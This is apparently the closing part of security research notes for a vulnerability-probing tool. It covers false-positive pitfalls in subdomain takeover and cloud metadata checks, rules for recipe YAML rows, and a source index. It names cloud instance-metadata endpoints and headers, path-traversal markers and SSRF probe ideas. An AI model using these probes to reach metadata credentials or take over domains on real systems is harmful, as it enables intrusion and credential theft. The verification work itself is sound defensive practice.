| Treating an empty 4xx body as "no marker present" | Most HTTP clients raise on 4xx and discard the body; a 404 that carries `NoSuchBucket`/`There isn't a GitHub Pages site here.`/`DEPLOYMENT_NOT_FOUND` will read as blank | Re-read the same URL with an error-body-preserving client (§S12); if the body appears, every prior "absent fingerprint" conclusion needs re-running |
| **`"Bucket name exists ⇒ takeover"** | S3 bucket names are global and creation is refused if owned; a 403 on `GET /` is *not* `NoSuchBucket` | Require the exact `NoSuchBucket` XML **and** `HeadBucket` 404 — measured response is 404 with `<Code>NoSuchBucket</Code>` (E3) |
| CloudFront `ViewerCertificateException` ⇒ takeover | CloudFront now requires a matching cert + refuses duplicate alternate domains | Add-alternate-domain attempt returns `CNAMEAlreadyExists` |
| `dig` NXDOMAIN on the provider host alone ⇒ takeover | NXDOMAIN just means the name is gone; binding may still require TXT proof | Check the `_asuid`/`_dnsauth`/`_vercel`/`_netlify` TXT |
| Wildcard-DNS "takeover" of `*.example.com` | GitHub warns only that wildcards *increase* risk; a wildcard with a verified apex is not claimable per-subdomain | Test one specific label that has its own record |
| Trusting `X-Forwarded-For`-bearing requests against Azure IMDS | Azure rejects any request carrying `X-Forwarded-For` **and** requires `Metadata: true` — a proxy hop breaks it by design | Send with and without the header; both must be probed |

---

## 8. Row-shaping notes for `recipes/*.yaml`

- **`where` rows:** one row per *parser/tier boundary*, not per payload. The measured differentials in §0.1 (urlsplit vs WHATWG; Python `join` vs Node `join`; NFKC fold) are each a row because each is a place where check and connect disagree.
- **`kill.observation` must name a status *or* a body substring** — "no traversal content" is too vague; `no root:x:0:0 in the body and /robots.txt on the same host returns 200` is checkable.
- **`kill.control` must be a different request that provably fires** — the sibling weak target, the benign document, the in-root file, the OAST destination that is accepted. A control that is the same request against the same target is not a control.
- **`kill.basis`** should carry the version cutoff where one exists (`lxml ≥ 5.0`, `libxml2 ≥ 2.9.0`, `.NET ≥ 4.5.2`, `PHP ≥ 8.0.0`) — a control that is version-conditional is only true on that version.
- **Two facts worth putting in `data/cloud/metadata.yaml`:** Oracle's primary path is `169.254.169.254/opc/v2/` with `Authorization: Bearer Oracle` (legacy `192.0.0.192` separate), and AWS IPv6 IMDS is `[fd00:ec2::254]`. The current table lists `192.0.0.192` and no IPv6 form.

## 9. Source index (all read 2026-11-27 unless dated)

| Topic | URL |
|---|---|
| AWS IMDSv2 token flow, hop limit, IPv6 IMDS | https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/instance-metadata-v2-how-it-works.html |
| AWS ECS task credentials `169.254.170.2` | https://docs.aws.amazon.com/AmazonECS/latest/developerguide/task-iam-roles.html |
| GCP metadata roots + `Metadata-Flavor: Google` | https://cloud.google.com/compute/docs/metadata/querying-metadata |
| Azure IMDS `Metadata: true`, no `X-Forwarded-For`, api-versions | https://learn.microsoft.com/en-us/azure/virtual-machines/instance-metadata-service |
| Alibaba `100.100.100.200`, token mode | https://www.alibabacloud.com/help/en/ecs/user-guide/use-instance-identities (updated 2026-06-21) |
| DigitalOcean `169.254.169.254/metadata/v1/` | https://docs.digitalocean.com/products/droplets/how-to/access-metadata/ (verified 2026-07-13) |
| Oracle `169.254.169.254/opc/v2/` + Bearer | https://docs.oracle.com/en-us/iaas/Content/Compute/Tasks/gettingmetadata.htm |
| Kubernetes SA token path/lifetime | https://kubernetes.io/docs/tasks/configure-pod-container/configure-service-account/ |
| nginx `merge_slashes`, `alias` | http://nginx.org/en/docs/http/ngx_http_core_module.html |
| Apache `mod_mime` multi-extension handler precedence | https://httpd.apache.org/docs/2.4/mod/mod_mime.html |
| PHP wrappers (`php://filter` not gated by `allow_url_fopen`) | https://www.php.net/manual/en/wrappers.php.php |
| PHP per-user ini (CGI/FastCGI only, 300 s TTL) | https://www.php.net/manual/en/configuration.file.per-user.php |
| PHP `libxml_disable_entity_loader` deprecated, libxml 2.9/2.13 | https://www.php.net/manual/en/function.libxml-disable-entity-loader.php |
| lxml 5.0 `resolve_entities='internal'` | https://lxml.de/5.0/changes-5.0.0.html ; https://lxml.de/FAQ.html |
| Python stdlib Expat no network by default | https://docs.python.org/3/library/xml.html |
| JAXP FSP on but external entities unrestricted | https://docs.oracle.com/en/java/javase/17/security/java-api-xml-processing-jaxp-security-guide.html |
| .NET `DtdProcessing` default `Prohibit` | https://learn.microsoft.com/en-us/dotnet/api/system.xml.xmlreadersettings.dtdprocessing |
| OWASP XXE CS (Java/.NET/.NET 4.5.2 matrix) | https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html |
| OWASP File Upload CS | https://cheatsheetseries.owasp.org/cheatsheets/File_Upload_Cheat_Sheet.html |
| S3 presigned (key bound, overwrite, expiry) | https://docs.aws.amazon.com/AmazonS3/latest/userguide/using-presigned-url.html |
| S3 `response-content-type` sets response header | https://docs.aws.amazon.com/AmazonS3/latest/API/API_GetObject.html |
| GCS V4 signing / `X-Goog-SignedHeaders` | https://cloud.google.com/storage/docs/access-control/signing-urls-manually (updated 2025-07-16) |
| Spring Boot actuator defaults | https://docs.spring.io/spring-boot/reference/actuator/endpoints.html |
| Azure custom-domain TXT `_asuid` | https://learn.microsoft.com/en-us/azure/app-service/manage-custom-dns-migrate-domain |
| GitHub Pages CNAME uniqueness + verify-first | https://docs.github.com/en/pages/configuring-a-custom-domain-for-your-github-pages-site/troubleshooting-custom-domains-and-github-pages |
| Subdomain takeover fingerprints/status | https://github.com/EdOverflow/can-i-take-over-xyz (HEAD) |
| Git repo layout (`HEAD`, `config`) | https://git-scm.com/docs/gitrepository-layout |
| Windows filename/path rules (trailing dot/space, `\`) | https://learn.microsoft.com/en-us/windows/win32/fileio/naming-a-file |
| RFC 3986 §7.4 rare IP formats | https://www.rfc-editor.org/rfc/rfc3986.txt |
| `inet_aton(3)` accepted forms | https://man7.org/linux/man-pages/man3/inet_aton.3.html (2025-05-17) |
| Unicode UTS #46 (NFKC/IDNA mapping) | https://www.unicode.org/reports/tr46/ (v17.0.0, 2025-09-04) |
| CVE-2026-67620 (OCI/Alibaba deny-list gap) | https://nvd.nist.gov/vuln/detail/CVE-2026-67620 (2026-08-08) |
| GHSA-cqp8-fcvh-x7r3 (IPv6 transition bypass) | https://github.com/pydantic/pydantic-ai/security/advisories/GHSA-cqp8-fcvh-x7r3 (2026-10-09) |
| libxml2 2.13.0 `XML_PARSE_NO_XXE` | https://gitlab.gnome.org/GNOME/libxml2/-/releases/v2.13.0 (2024-06-12) |
| **E3 measured this run** — S3 `NoSuchBucket` 404 XML shape | `GET https://<nonexistent>.s3.amazonaws.com/` → 404, 342 bytes, `<Code>NoSuchBucket</Code><Message>The specified bucket does not exist</Message>` |
| **E3 measured this run** — GitHub Pages 404 marker | `GET https://<nonexistent>.github.io/` → 404, ~9.1 KB, `<strong>There isn't a GitHub Pages site here.</strong>` |
| **E3 measured this run** — parser differentials | `docs/research/exposure.md` §0.1 (Python 3.13.15 `urlsplit`/`inet_aton`/`os.path.join`, Node 24.20.0 WHATWG URL) |

### Open gaps (honestly unresolved)

1. **Tomcat `..;/` version matrix** — no Tomcat doc read; the probe is specified but the affected-version claim is not.
2. **Spring `PathPattern` `%2f` handling** — asserted from field experience only.
3. **`gopher://` support per modern client** — depends on the HTTP library; must be probed per target.
4. **GCS/Azure presigned `response-*` override behaviour** — S3 documented; the other two were not verified this run.
5. **Mercurial `.hg/requires` contents**, **Go pprof index strings**, **Slack webhook validation without a POST** — unverified.
6. **IPv6/`0.0.0.0` routing to loopback** — parser behaviour measured locally; connect behaviour is platform- and firewall-dependent, so treat it as a probe, not a fact.
